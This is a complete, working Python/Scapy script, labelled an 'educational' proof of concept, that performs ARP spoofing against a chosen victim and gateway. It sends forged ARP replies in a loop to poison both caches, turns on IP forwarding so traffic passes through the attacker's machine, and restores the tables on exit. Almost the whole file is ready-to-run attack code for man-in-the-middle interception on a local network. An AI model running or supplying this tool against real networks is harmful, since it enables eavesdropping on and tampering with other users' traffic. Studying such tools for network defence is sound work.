#!/usr/bin/env python3
import argparse
import sys
import time
import signal
import os


if os.geteuid() != 0:
    sys.exit(1)

try:
    from scapy.all import (
        ARP,           # ARP packet class
        Ether,         # Ethernet frame class
        sendp,         # Send packets at Layer 2
        send,          # Send packets at Layer 3
        getmacbyip,    # Resolve IP to MAC address
        get_if_hwaddr, # Get MAC address of interface
        conf           # Scapy configuration
    )
except ImportError:
    print("[!] Scapy is not installed")
    sys.exit(1)


class ARPSpoofer:
    def __init__(self, target_ip: str, gateway_ip: str, interface: str = None):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interface = interface or conf.iface
        self.running = False
        
        print(f"[*] Resolving MAC addresses...")
        self.target_mac = self._get_mac(target_ip)
        self.gateway_mac = self._get_mac(gateway_ip)
        self.attacker_mac = get_if_hwaddr(self.interface)
        
        if not self.target_mac:
            raise ValueError(f"Could not resolve MAC for target: {target_ip}")
        if not self.gateway_mac:
            raise ValueError(f"Could not resolve MAC for gateway: {gateway_ip}")
            
        print(f"[+] Target  : {target_ip} -> {self.target_mac}")
        print(f"[+] Gateway : {gateway_ip} -> {self.gateway_mac}")
        print(f"[+] Attacker: {self.interface} -> {self.attacker_mac}")
    
    def _get_mac(self, ip: str) -> str:
        try:
            return getmacbyip(ip)
        except Exception:
            return None
    
    def _create_arp_packet(self, target_ip: str, target_mac: str, spoof_ip: str) -> Ether:
        ether = Ether(
            dst=target_mac,      # Send to target
            src=self.attacker_mac # From our MAC
        )
        
        # Create ARP reply
        arp = ARP(
            op=2,                # 2 = ARP Reply (is-at)
            pdst=target_ip,      # Target IP (who updates cache)
            hwdst=target_mac,    # Target MAC
            psrc=spoof_ip,       # IP we're spoofing
        )
        
        return ether / arp  # Combine layers
    
    def _poison(self):

        victim_packet = self._create_arp_packet(
            target_ip=self.target_ip,
            target_mac=self.target_mac,
            spoof_ip=self.gateway_ip  # Pretend to be gateway
        )
        
        # Packet 2: Poison gateway's ARP cache
        gateway_packet = self._create_arp_packet(
            target_ip=self.gateway_ip,
            target_mac=self.gateway_mac,
            spoof_ip=self.target_ip  # Pretend to be victim
        )
        
        # Send packets at Layer 2 (Ethernet)
        sendp(victim_packet, iface=self.interface, verbose=False)
        sendp(gateway_packet, iface=self.interface, verbose=False)
    
    def _restore(self):
        # Restore victim: gateway_ip -> gateway_mac (correct)
        victim_restore = Ether(dst=self.target_mac) / ARP(
            op=2,
            pdst=self.target_ip,
            hwdst=self.target_mac,
            psrc=self.gateway_ip,
            hwsrc=self.gateway_mac  # Correct gateway MAC
        )
        
        # Restore gateway: target_ip -> target_mac (correct)
        gateway_restore = Ether(dst=self.gateway_mac) / ARP(
            op=2,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
            psrc=self.target_ip,
            hwsrc=self.target_mac  # Correct target MAC
        )
        
        # Send multiple times to ensure cache update
        for _ in range(5):
            sendp(victim_restore, iface=self.interface, verbose=False)
            sendp(gateway_restore, iface=self.interface, verbose=False)
            time.sleep(0.2)
        
        print("[+] ARP tables restored")
    
    def start(self, interval: float = 1.0):
        self.running = True
        packet_count = 0
        
        print(f"\nStarting ARP spoofing attack...")
        print(f"Press Ctrl+C to stop and restore ARP tables\n")
        
        print("Enabling IP forwarding...")
        if sys.platform == "darwin":
            os.system("sudo sysctl -w net.inet.ip.forwarding=1")
        else:
            os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
        
        try:
            while self.running:
                self._poison()
                packet_count += 2
                print(f"\r[*] Packets sent: {packet_count}", end="", flush=True)
                time.sleep(interval)
                
        except KeyboardInterrupt:
            pass
        finally:
            # Always restore ARP tables on exit
            self._restore()
            # Disable IP forwarding
            if sys.platform == "darwin":
                os.system("sudo sysctl -w net.inet.ip.forwarding=0")
            else:
                os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")
            print("[*] IP forwarding disabled")
    
    def stop(self):
        self.running = False


def main():
    parser = argparse.ArgumentParser(
        description="ARP Spoofing PoC - Educational Purposes Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    
    parser.add_argument(
        "-t", "--target",
        required=True,
        help="Target/Victim IP address"
    )
    parser.add_argument(
        "-g", "--gateway",
        required=True,
        help="Gateway/Router IP address"
    )
    parser.add_argument(
        "-i", "--interface",
        default=None,
        help="Network interface (default: auto-detect)"
    )
    parser.add_argument(
        "--interval",
        type=float,
        default=1.0,
        help="Interval between packets in seconds (default: 1.0)"
    )
    
    args = parser.parse_args()
    
    print("""ARP Spoofing Proof of Concept""")
    
    try:
        spoofer = ARPSpoofer(
            target_ip=args.target,
            gateway_ip=args.gateway,
            interface=args.interface
        )
        spoofer.start(interval=args.interval)
        
    except ValueError as e:
        print(f"Error: {e}")
        sys.exit(1)
    except PermissionError:
        print("Permission denied. Run with sudo.")
        sys.exit(1)


if __name__ == "__main__":
    main()
